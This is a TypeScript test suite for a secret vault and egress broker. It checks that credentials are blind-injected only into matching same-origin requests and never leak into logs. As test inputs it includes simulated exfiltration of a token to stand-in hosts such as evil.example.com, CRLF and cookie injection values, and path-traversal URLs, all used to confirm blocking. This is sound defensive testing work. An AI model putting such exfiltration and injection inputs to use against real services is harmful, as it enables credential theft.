// SPDX-License-Identifier: Apache-2.0
// Phase 3 blind injection without Chrome: the vault, composed lease vaults, a real HostEgressBroker against
// loopback HTTP servers, and the CDP Fetch request stage over a scripted client.
import { afterAll, beforeAll, describe, expect, test } from "bun:test";
import { once } from "node:events";
import http from "node:http";
import type net from "node:net";
import {
  type ExfilAttemptEvent,
  LeaseStateMachine,
  type RequestHookHandler,
  SecretVaultError,
  StaleGenerationError,
} from "@belljar/contracts";
import type { QuietCdpClient } from "../src/cdp.ts";
import { QuietBrowserControl } from "../src/control.ts";
import { composeSecretVaults, HostEgressBroker, SecretVault } from "../src/egress.ts";
import * as LeaseSecrets from "../src/lease-secrets.ts";
import type { ActiveLeaseRecord } from "../src/slot-binding.ts";

const TOKEN = "blind-T0ken-9f8e7d6c5b4a";
const SESSION = "sess-Value-0123456789";
const API = "https://api.example.com";

const bearer = { target: { kind: "header", name: "Authorization", prefix: "Bearer " } } as const;
const errorCode = (fn: () => unknown): string | undefined => {
  try {
    fn();
  } catch (error) {
    if (error instanceof SecretVaultError) {
      expect(error.message).not.toContain(TOKEN);
      return error.code;
    }
    throw error;
  }
  return undefined;
};

describe("SecretVault blind injection", () => {
  test("inject makes a secret blind-only unless allowDomFill, and the handle carries the normalized rule", () => {
    const vault = new SecretVault();
    const blind = vault.register("API", TOKEN, {
      allowedOrigins: [API],
      inject: { ...bearer, pathPrefixes: ["/api/"], methods: ["get"] },
    });
    expect(blind).toMatchObject({ blindOnly: true, inject: { pathPrefixes: ["/api"], methods: ["GET"] } });
    expect(JSON.stringify(blind)).not.toContain(TOKEN);
    expect(errorCode(() => vault.resolveForOrigin("API", API))).toBe("blind_only_secret");
    const fillable = vault.register("API2", TOKEN, {
      allowedOrigins: [API],
      inject: bearer,
      allowDomFill: true,
    });
    expect(fillable.blindOnly).toBeUndefined();
    expect(vault.resolveForOrigin("API2", API)).toBe(TOKEN);
  });

  test("refuses TOTP injection, forbidden headers, and values that would break the header or cookie", () => {
    const vault = new SecretVault();
    const seed = "JBSWY3DPEHPK3PXPJBSWY3DP";
    expect(
      errorCode(() => vault.register("T", seed, { allowedOrigins: [API], type: "totp", inject: bearer })),
    ).toBe("invalid_secret");
    const host = { target: { kind: "header", name: "Host" } } as const;
    expect(errorCode(() => vault.register("H", TOKEN, { allowedOrigins: [API], inject: host }))).toBe(
      "invalid_secret",
    );
    expect(
      errorCode(() => vault.register("C", `${TOKEN}\r\nx: y`, { allowedOrigins: [API], inject: bearer })),
    ).toBe("invalid_secret");
    const cookie = { target: { kind: "cookie", name: "sid" } } as const;
    expect(
      errorCode(() => vault.register("K", `${TOKEN};evil=1`, { allowedOrigins: [API], inject: cookie })),
    ).toBe("invalid_secret");
    expect(
      errorCode(() =>
        vault.register("HTTP_PUB", TOKEN, { allowedOrigins: ["http://api.example.com"], inject: bearer }),
      ),
    ).toBe("invalid_secret");
    expect(vault.size).toBe(0);
  });

  test("registerWithRestore restores prior secret on rollback and never clobbers a concurrent write", () => {
    const vault = new SecretVault();
    const seed1 = "JBSWY3DPEHPK3PXPJBSWY3DP";
    const seed2 = "GEZDGNBVGY3TQOJQGEZDGNBV";
    vault.register("T", seed1, { allowedOrigins: [API], type: "totp" });
    const txReplace = vault.registerWithRestore("T", seed2, { allowedOrigins: [API], type: "totp" });
    txReplace.rollback();
    // Prior TOTP key must remain intact and generate a valid 6-digit code.
    expect(vault.resolveForOrigin("T", API)).toMatch(/^\d{6}$/);

    // Concurrent replacement: tx1 rolls back after tx2 already committed a newer value -> tx2 survives.
    const tx1 = vault.registerWithRestore("API", "first-secret-1111", { allowedOrigins: [API] });
    const tx2 = vault.registerWithRestore("API", "second-secret-2222", { allowedOrigins: [API] });
    tx2.commit();
    tx1.rollback();
    expect(vault.resolveForOrigin("API", API)).toBe("second-secret-2222");
  });

  test("getHandle and resolveBlindInjections respect principal, origin, path boundary, and method", () => {
    const vault = new SecretVault();
    vault.register("API", TOKEN, {
      allowedOrigins: [API],
      principalId: "tenant-a",
      inject: { ...bearer, pathPrefixes: ["/api"], methods: ["GET"] },
    });
    expect(vault.getHandle("API", "tenant-a")?.name).toBe("API");
    expect(vault.getHandle("API", "tenant-b")).toBeUndefined();
    expect(vault.getHandle("API")).toBeUndefined();
    const names = (url: string, method = "GET", principal = "tenant-a") =>
      vault.resolveBlindInjections(url, method, principal).map((e) => e.secretName);
    expect(names(`${API}/api`)).toEqual(["API"]);
    expect(names(`${API}/api/me?x=1`, "get")).toEqual(["API"]);
    expect(vault.resolveBlindInjections(`${API}/api/me`, "GET", "tenant-a")[0]?.value).toBe(TOKEN);
    expect(names(`${API}/api-evil`)).toEqual([]);
    expect(names(`${API}/api/%2e%2e/admin`)).toEqual([]);
    expect(names(`${API}/api/%2fadmin`)).toEqual([]);
    expect(names(`${API}/api/%5cadmin`)).toEqual([]);
    expect(names(`${API}/api//admin`)).toEqual([]);
    expect(names(`${API}/other`)).toEqual([]);
    expect(names(`${API}/api/me`, "POST")).toEqual([]);
    expect(names("https://evil.example.com/api/me")).toEqual([]);
    expect(names(`${API}/api/me`, "GET", "tenant-b")).toEqual([]);
  });

  test("delete, re-register, and clear zero TOTP key bytes", () => {
    const zeroed: Buffer[] = [];
    const fill = Buffer.prototype.fill;
    Buffer.prototype.fill = function (this: Buffer, ...args: Parameters<Buffer["fill"]>) {
      if (args[0] === 0) zeroed.push(this);
      return fill.apply(this, args);
    } as Buffer["fill"];
    try {
      const vault = new SecretVault();
      const totp = { allowedOrigins: [API], type: "totp" as const };
      vault.register("T1", "JBSWY3DPEHPK3PXPJBSWY3DP", totp);
      vault.delete("T1");
      expect(zeroed).toHaveLength(1);
      vault.register("T2", "JBSWY3DPEHPK3PXPJBSWY3DP", totp);
      vault.register("T2", "GEZDGNBVGY3TQOJQGEZDGNBV", totp);
      vault.register("T3", "GEZDGNBVGY3TQOJQGEZDGNBV", totp);
      vault.clear();
      expect(zeroed).toHaveLength(4);
      for (const key of zeroed) {
        expect(key.length).toBe(15);
        expect(key.every((b) => b === 0)).toBe(true);
      }
    } finally {
      Buffer.prototype.fill = fill;
    }
  });
});

describe("composeSecretVaults", () => {
  test("an event about one vault's secret does not show the other's", () => {
    const [one, two] = [new SecretVault(), new SecretVault()];
    one.register("one", "correcthorse", { allowedOrigins: ["https://app.example.com"] });
    two.register("two", "batterystaple", { allowedOrigins: ["https://app.example.com"] });
    const both = composeSecretVaults(one, two);
    const url = "https://correcthorse.evil.test/?p=batterystaple";
    const seen = [both.inspectOutbound({ url }), both.unscannableBody(url)];
    const body = both.bodyScanner(url)?.push(Buffer.from("batterystaple")).exfil;
    for (const event of [...seen, body])
      expect([event?.url, event?.targetOrigin]).toEqual([
        "https://[REDACTED:one].evil.test/?p=[REDACTED:two]",
        "https://[REDACTED:one].evil.test",
      ]);
  });

  const OTHER = "https://other.example.com";
  const build = () => {
    const provider = new SecretVault();
    const lease = new SecretVault();
    provider.register("SHARED", "provider-value-111", { allowedOrigins: [API, OTHER], inject: bearer });
    provider.register("PROV", "provider-only-222", { allowedOrigins: [API, OTHER] });
    lease.register("SHARED", "lease-value-333", {
      allowedOrigins: [API],
      allowDomFill: true,
      inject: bearer,
    });
    lease.register("LEASE", "lease-only-444", { allowedOrigins: [API] });
    return { provider, lease, vault: composeSecretVaults(provider, lease) };
  };

  test("the lease vault wins on names; list and blind injections merge by name", () => {
    const { vault } = build();
    expect(vault.size).toBe(4);
    expect(vault.resolveForOrigin("SHARED", API)).toBe("lease-value-333");
    expect(vault.resolveForOrigin("PROV", API)).toBe("provider-only-222");
    expect(vault.getHandle("SHARED")?.allowedOrigins).toEqual([API]);
    expect(
      vault
        .list()
        .map((h) => h.name)
        .sort(),
    ).toEqual(["LEASE", "PROV", "SHARED"]);
    expect(vault.resolveBlindInjections(`${API}/x`, "GET").map((e) => e.value)).toEqual(["lease-value-333"]);

    // Lease overriding a provider blind-injected secret with a non-inject secret shadows the provider rule.
    const prov2 = new SecretVault();
    const lease2 = new SecretVault();
    prov2.register("TOK", "prov-tok-1111", { allowedOrigins: [API], inject: bearer });
    lease2.register("TOK", "lease-dom-2222", { allowedOrigins: [API] });
    const composed2 = composeSecretVaults(prov2, lease2);
    expect(composed2.resolveBlindInjections(`${API}/x`, "GET")).toEqual([]);
  });

  test("exfil scanning, streamed bodies, redaction, sockets, and shared origins enforce both vaults", () => {
    const { provider, lease, vault } = build();
    const evil = "https://evil.example.com/c";
    expect(vault.inspectOutbound({ url: `${evil}?a=provider-only-222` })?.secretName).toBe("PROV");
    expect(vault.inspectOutbound({ url: evil, headers: { x: "lease-only-444" } })?.secretName).toBe("LEASE");
    expect(vault.inspectOutbound({ url: `${OTHER}/c?a=lease-only-444` })?.secretName).toBe("LEASE");
    expect(vault.inspectOutbound({ url: `${API}/c?a=lease-only-444&b=provider-only-222` })).toBeNull();
    expect(vault.unscannableBody(evil)?.encoding).toBe("unscannable");

    const scanner = vault.bodyScanner(evil);
    if (!scanner) throw new Error("expected a scanner");
    const clean = Buffer.from("x".repeat(100));
    const out = [scanner.push(clean.subarray(0, 37)).forward, scanner.push(clean.subarray(37)).forward];
    out.push(scanner.end());
    expect(Buffer.concat(out).equals(clean)).toBe(true);
    const leaky = vault.bodyScanner(evil);
    expect(leaky?.push(Buffer.from("aa lease-o")).exfil).toBeNull();
    expect(leaky?.push(Buffer.from("nly-444 zz")).exfil?.secretName).toBe("LEASE");

    const text = vault.redact("provider-only-222 lease-only-444 lease-value-333 provider-value-111");
    expect(text).toBe("[REDACTED:PROV] [REDACTED:LEASE] [REDACTED:SHARED] [REDACTED:SHARED]");
    expect(vault.sharedOrigins()).toEqual([API]);
    expect(vault.allowsWebSocket("wss://api.example.com/ws")).toBe(true);
    expect(vault.allowsWebSocket("wss://other.example.com/ws")).toBe(false);
    lease.clear();
    expect(vault.sharedOrigins()).toEqual([API, OTHER]);
    provider.clear();
    expect(vault.size).toBe(0);
  });

  test("onRegister listens to both vaults and unsubscribes from both, idempotently", () => {
    const { provider, lease, vault } = build();
    let calls = 0;
    const off = vault.onRegister(() => calls++);
    provider.register("P2", "provider-two-555", { allowedOrigins: [API] });
    lease.register("L2", "lease-two-666", { allowedOrigins: [API] });
    expect(calls).toBe(2);
    off();
    off();
    lease.register("L3", "lease-three-777", { allowedOrigins: [API] });
    expect(calls).toBe(2);
  });
});

describe("lease secret custody", () => {
  test("register needs a live lease at its generation, caps new names, and clear wipes the vault", () => {
    const machine = new LeaseStateMachine({
      leaseId: "L",
      principalId: "tenant",
      deadlineMs: Date.now() + 60_000,
    });
    const record = { machine, secretVault: new SecretVault() } as unknown as ActiveLeaseRecord;
    const custody = { leases: new Map([["L", record]]) };
    const body = (name: string) => ({ name, value: TOKEN, allowedOrigins: [API] });
    expect(() => LeaseSecrets.registerLeaseSecret(custody, "L", 1, body("A"))).toThrow("pending");
    let gen = machine.transition("allocated", 1);
    gen = machine.transition("rebinding", gen);
    gen = machine.transition("ready", gen);
    expect(() => LeaseSecrets.registerLeaseSecret(custody, "L", gen + 1, body("A"))).toThrow(
      StaleGenerationError,
    );
    expect(() => LeaseSecrets.registerLeaseSecret(custody, "missing", gen, body("A"))).toThrow(
      StaleGenerationError,
    );
    for (let i = 0; i < 64; i++) LeaseSecrets.registerLeaseSecret(custody, "L", gen, body(`S${i}`), "tenant");
    expect(errorCode(() => LeaseSecrets.registerLeaseSecret(custody, "L", gen, body("X")))).toBe(
      "secret_limit_exceeded",
    );
    expect(LeaseSecrets.registerLeaseSecret(custody, "L", gen, body("S0"), "tenant").principalId).toBe(
      "tenant",
    );
    expect(LeaseSecrets.listLeaseSecrets(custody, "L", gen)).toHaveLength(64);
    expect(LeaseSecrets.deleteLeaseSecret(custody, "L", gen, "S1")).toBe(true);
    const provider = new SecretVault();
    provider.register("PROV", "provider-only-222", { allowedOrigins: [API] });
    expect(LeaseSecrets.getLeaseSecretVault(custody, "L", provider)?.size).toBe(64);
    expect(LeaseSecrets.getLeaseSecretVault(custody, "missing", provider)).toBe(provider);
    LeaseSecrets.clearLeaseSecrets(custody, "L");
    LeaseSecrets.clearLeaseSecrets(custody, "missing");
    expect(record.secretVault?.size).toBe(0);
  });
});

interface Echo {
  srv: http.Server;
  origin: string;
  seen: Array<{ path: string; method: string; headers: http.IncomingHttpHeaders }>;
}

async function echoServer(): Promise<Echo> {
  const seen: Echo["seen"] = [];
  const srv = http.createServer((req, res) => {
    seen.push({ path: req.url ?? "", method: req.method ?? "", headers: req.headers });
    req.resume();
    req.on("end", () =>
      res
        .writeHead(200, {
          "content-type": "text/plain",
          ...(req.url?.includes("echo-secret") ? { "x-custom-echo": `leaked-${TOKEN}` } : {}),
        })
        .end("ok"),
    );
  });
  srv.listen(0, "127.0.0.1");
  await once(srv, "listening");
  return { srv, origin: `http://127.0.0.1:${(srv.address() as net.AddressInfo).port}`, seen };
}

function viaProxy(
  port: number,
  url: string,
  init: { method?: string; headers?: Record<string, string> } = {},
): Promise<{ status: number; egress?: string }> {
  return new Promise((resolve, reject) => {
    const req = http.request(
      {
        host: "127.0.0.1",
        port,
        method: init.method ?? "GET",
        path: url,
        headers: init.headers ?? {},
        agent: false,
      },
      (res) => {
        res.resume();
        res.on("end", () =>
          resolve({ status: res.statusCode ?? 0, egress: res.headers["x-belljar-egress"] as string }),
        );
      },
    );
    req.on("error", reject);
    req.end();
  });
}

describe("HostEgressBroker plain-HTTP blind injection", () => {
  let allowed: Echo;
  let other: Echo;
  let broker: HostEgressBroker;
  let lease: SecretVault;
  const events: ExfilAttemptEvent[] = [];
  const bindLease = () =>
    broker.bind(
      "lease-blind",
      1,
      { allowLoopbackOrigins: [allowed.origin, other.origin] },
      undefined,
      lease,
      "tenant",
    );

  beforeAll(async () => {
    allowed = await echoServer();
    other = await echoServer();
    broker = await HostEgressBroker.start({ onExfilAttempt: (e) => events.push(e) });
    lease = new SecretVault();
    const scope = { allowedOrigins: [allowed.origin], principalId: "tenant" };
    lease.register("API", TOKEN, {
      ...scope,
      inject: { ...bearer, pathPrefixes: ["/api"], methods: ["GET"] },
    });
    lease.register("SID", SESSION, { ...scope, inject: { target: { kind: "cookie", name: "sid" } } });
    bindLease();
  });

  afterAll(async () => {
    await broker.close();
    for (const s of [allowed, other]) s.srv.close();
  });

  const last = (echo: Echo) => echo.seen.at(-1)?.headers ?? {};

  test("injects the header and merges the cookie on a matching origin, path, and method", async () => {
    const res = await viaProxy(broker.port, `${allowed.origin}/api/me`, {
      headers: { authorization: "Bearer page-supplied", cookie: "a=1; sid=old; b=2" },
    });
    expect(res.status).toBe(200);
    expect(last(allowed).authorization).toBe(`Bearer ${TOKEN}`);
    expect(last(allowed).cookie).toBe(`a=1; b=2; sid=${SESSION}`);
  });

  test("leaves wrong path boundaries, wrong methods, and other origins alone", async () => {
    await viaProxy(broker.port, `${allowed.origin}/api-evil`);
    expect(last(allowed).authorization).toBeUndefined();
    expect(last(allowed).cookie).toBe(`sid=${SESSION}`);
    await viaProxy(broker.port, `${allowed.origin}/api/me`, { method: "POST" });
    expect(last(allowed).authorization).toBeUndefined();
    await viaProxy(broker.port, `${other.origin}/api/me`);
    expect(last(other).authorization).toBeUndefined();
    expect(last(other).cookie).toBeUndefined();
  });

  test("refuses blind injection on cross-site/foreign initiator requests and scrubs custom response headers", async () => {
    const crossOriginCases: Array<Record<string, string>> = [
      { "sec-fetch-site": "cross-site" },
      { "sec-fetch-site": "same-site" },
      { origin: other.origin },
      { origin: "null" },
      { referer: `${other.origin}/attack.html` },
    ];
    for (const headers of crossOriginCases) {
      await viaProxy(broker.port, `${allowed.origin}/api/me`, { headers });
      expect(last(allowed).authorization).toBeUndefined();
      expect(last(allowed).cookie).toBeUndefined();
    }
    // Same-origin initiator still receives blind injection, and custom response headers are scrubbed in receipts.
    await viaProxy(broker.port, `${allowed.origin}/api/me?echo-secret=1`, {
      headers: { "sec-fetch-site": "same-origin", origin: allowed.origin, referer: `${allowed.origin}/app` },
    });
    expect(last(allowed).authorization).toBe(`Bearer ${TOKEN}`);
    expect(last(allowed).cookie).toBe(`sid=${SESSION}`);
    expect(JSON.stringify(broker.getReceipts())).not.toContain(TOKEN);
  });

  test("receipts never carry the plaintext, and carrying it to another origin is refused", async () => {
    expect(JSON.stringify(broker.getReceipts())).not.toContain(TOKEN);
    expect(JSON.stringify(broker.getReceipts())).not.toContain(SESSION);
    const hits = other.seen.length;
    const res = await viaProxy(broker.port, `${other.origin}/steal`, { headers: { "x-leak": TOKEN } });
    expect([res.status, res.egress]).toEqual([403, "exfiltration_blocked"]);
    expect(other.seen).toHaveLength(hits);
    expect(events.at(-1)?.secretName).toBe("API");
  });

  test("revoke drops the lease vault from the broker", async () => {
    broker.revoke();
    broker.bind("lease-next", 1, { allowLoopbackOrigins: [allowed.origin, other.origin] });
    await viaProxy(broker.port, `${allowed.origin}/api/me`);
    expect(last(allowed).authorization).toBeUndefined();
    const res = await viaProxy(broker.port, `${other.origin}/steal`, { headers: { "x-leak": TOKEN } });
    expect(res.status).toBe(200);
    broker.revoke();
    bindLease();
  });
});

describe("CDP Fetch request stage blind injection", () => {
  const ALLOWED = "https://127.0.0.1:8443";
  const FORBIDDEN = "https://127.0.0.2:8443";
  const PLAIN = "http://127.0.0.1:8080";

  async function harness(hook?: RequestHookHandler) {
    const handlers = new Map<string, Set<(params: Record<string, unknown>, sessionId?: string) => void>>();
    const sent: Array<{ method: string; params: Record<string, unknown> }> = [];
    const cdp = {
      isClosed: false,
      browserVersion: "test",
      on(method: string, handler: (params: Record<string, unknown>, sessionId?: string) => void) {
        const set = handlers.get(method) ?? new Set();
        handlers.set(method, set);
        set.add(handler);
        return () => set.delete(handler);
      },
      async send(method: string, params: Record<string, unknown> = {}) {
        sent.push({ method, params });
        return {};
      },
      async getMainFrameId() {
        return "frame-main";
      },
    } as unknown as QuietCdpClient;
    const vault = new SecretVault();
    vault.register("API", TOKEN, {
      allowedOrigins: [ALLOWED, FORBIDDEN, PLAIN],
      principalId: "tenant",
      inject: bearer,
    });
    const broker = await HostEgressBroker.start();
    const control = await QuietBrowserControl.attach({
      leaseId: "lease-fetch",
      principalId: "tenant",
      generation: 1,
      capability: "full",
      deadlineMs: Date.now() + 60_000,
      cdp,
      sessionId: "sess-blind",
      preEnabled: true,
      initialMainFrameId: "frame-main",
      broker,
      egressPolicy: { followOffsiteRedirects: true, allowLoopbackOrigins: [ALLOWED, PLAIN] },
      readiness: { engineVersion: "test" } as Parameters<typeof QuietBrowserControl.attach>[0]["readiness"],
      assertActive: () => {},
      secretVault: vault,
    });
    if (hook) await control.setRequestHook(hook);
    const paused = (
      requestId: string,
      request: Record<string, unknown>,
      extra: Record<string, unknown> = {},
    ) => {
      for (const fn of handlers.get("Fetch.requestPaused") ?? []) {
        fn({ requestId, resourceType: "Fetch", request, ...extra }, "sess-blind");
      }
    };
    const emit = (method: string, params: Record<string, unknown>) => {
      for (const fn of handlers.get(method) ?? []) fn(params, "sess-blind");
    };
    const resolution = async (requestId: string) => {
      for (let i = 0; i < 100; i++) {
        const hit = sent.find((s) => s.method.startsWith("Fetch.") && s.params.requestId === requestId);
        if (hit) return hit;
        await new Promise((r) => setTimeout(r, 5));
      }
      throw new Error(`request ${requestId} never resolved`);
    };
    const close = async () => {
      await control.close().catch(() => {});
      await broker.close();
    };
    return { paused, emit, resolution, close, control };
  }

  const headerOf = (hit: { params: Record<string, unknown> }, name: string) =>
    (hit.params.headers as Array<{ name: string; value: string }> | undefined)?.find(
      (h) => h.name.toLowerCase() === name,
    )?.value;

  test("injects after the hook (which never sees the token) and keeps hook headers", async () => {
    const seenByHook: Array<Record<string, string>> = [];
    const t = await harness(async (req) => {
      seenByHook.push(req.headers);
      return { kind: "setHeaders", headers: { "x-hook": "1", authorization: "Bearer hook" } };
    });
    try {
      t.paused("r1", { url: `${ALLOWED}/api/me`, method: "GET", headers: { accept: "*/*" } });
      const hit = await t.resolution("r1");
      expect(hit.method).toBe("Fetch.continueRequest");
      expect(headerOf(hit, "authorization")).toBe(`Bearer ${TOKEN}`);
      expect(headerOf(hit, "x-hook")).toBe("1");
      expect(headerOf(hit, "accept")).toBe("*/*");
      expect(JSON.stringify(seenByHook)).not.toContain(TOKEN);
      expect(JSON.stringify(t.control.networkReceipts())).not.toContain(TOKEN);
    } finally {
      await t.close();
    }
  });

  test("checks egress before injecting, skips plain http, and refuses exfil to another origin", async () => {
    const t = await harness();
    try {
      t.paused("r-ok", { url: `${ALLOWED}/x`, method: "GET", headers: {} });
      expect(headerOf(await t.resolution("r-ok"), "authorization")).toBe(`Bearer ${TOKEN}`);

      t.paused("r-forbidden", { url: `${FORBIDDEN}/x`, method: "GET", headers: {} });
      const forbidden = await t.resolution("r-forbidden");
      expect(forbidden.method).toBe("Fetch.failRequest");
      expect(JSON.stringify(forbidden.params)).not.toContain(TOKEN);

      t.paused("r-plain", { url: `${PLAIN}/x`, method: "GET", headers: {} });
      const plain = await t.resolution("r-plain");
      expect([plain.method, plain.params.headers]).toEqual(["Fetch.continueRequest", undefined]);

      // A redirect hop to another origin is a fresh paused request: nothing injected.
      t.paused("r-hop", { url: "https://evil.example.com/landing", method: "GET", headers: {} });
      const hop = await t.resolution("r-hop");
      expect([hop.method, hop.params.headers]).toEqual(["Fetch.continueRequest", undefined]);

      // Cross-origin initiator (Sec-Fetch-Site, Origin, Referer, or cross-origin tracked frame) gets no blind auth.
      t.paused("r-csrf-sfs", {
        url: `${ALLOWED}/x`,
        method: "GET",
        headers: { "Sec-Fetch-Site": "cross-site" },
      });
      expect(headerOf(await t.resolution("r-csrf-sfs"), "authorization")).toBeUndefined();

      t.paused("r-csrf-org", {
        url: `${ALLOWED}/x`,
        method: "GET",
        headers: { Origin: "https://evil.example.com" },
      });
      expect(headerOf(await t.resolution("r-csrf-org"), "authorization")).toBeUndefined();

      t.paused("r-csrf-null", { url: `${ALLOWED}/x`, method: "GET", headers: { Origin: "null" } });
      expect(headerOf(await t.resolution("r-csrf-null"), "authorization")).toBeUndefined();

      t.paused("r-csrf-ref", {
        url: `${ALLOWED}/x`,
        method: "GET",
        headers: { Referer: "https://evil.example.com/p" },
      });
      expect(headerOf(await t.resolution("r-csrf-ref"), "authorization")).toBeUndefined();

      t.emit("Page.frameNavigated", { frame: { id: "frame-evil", url: "https://evil.example.com/embed" } });
      t.paused(
        "r-csrf-frame",
        { url: `${ALLOWED}/x`, method: "GET", headers: {} },
        { frameId: "frame-evil" },
      );
      expect(headerOf(await t.resolution("r-csrf-frame"), "authorization")).toBeUndefined();

      t.paused("r-exfil", { url: `https://evil.example.com/c?t=${TOKEN}`, method: "GET", headers: {} });
      expect((await t.resolution("r-exfil")).params).toEqual({
        requestId: "r-exfil",
        errorReason: "AccessDenied",
      });
      expect(JSON.stringify(t.control.networkReceipts())).not.toContain(TOKEN);
    } finally {
      await t.close();
    }
  });
});
